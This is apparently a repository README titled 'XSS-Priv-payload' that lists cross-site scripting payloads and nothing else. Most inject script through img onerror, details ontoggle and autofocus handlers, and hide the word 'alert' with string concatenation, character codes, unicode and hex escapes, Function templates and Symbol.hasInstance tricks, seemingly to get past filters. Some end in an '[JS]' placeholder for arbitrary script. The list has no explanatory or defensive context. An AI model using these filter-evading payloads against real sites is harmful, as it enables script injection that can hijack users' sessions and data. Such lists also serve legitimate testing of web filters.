# XSS-Priv-payload
```
<alert(1) onfocus="attributes[0].value=localName,new onfocus" autofocus tabindex=1>
```
```
<img src onerror="[].filter.constructor('('+('al'+'ert')+')(1)')()">
```
```
<img src onerror="[].filter.constructor(''+String.fromCharCode(97,108,101,114,116)+'(1)')()">
```
```
<img src onerror="[].filter.constructor('\u0061\u006c\u0065\u0072\u0074(1)')()">
```
```
<img src onerror="[].filter.constructor('\x61\x6c\x65\x72\x74(1)')()">
```
```
<img src onerror="([][Symbol.hasInstance]=eval,[]instanceof{[Symbol.hasInstance](){\u0061\u006c\u0065\u0072\u0074(0)}})">
```
```
<img src onerror="let _=alert+0,x='alert'+_[14]+_[15];Array.prototype[Symbol.hasInstance]=eval;x instanceof []">
```
```
<img src onerror="Function`al\x65rt\x281\x29`()">
```
```
<x x="&quot;"onerror=[JS]>
```
```
<details/open/id="&quot;"ontoggle=[JS]>
```
```
<details/open/id="&quot;"ontoggle=[JS]>
```
```
<details open id="' &quot;'"ontoggle=[JS]>
```
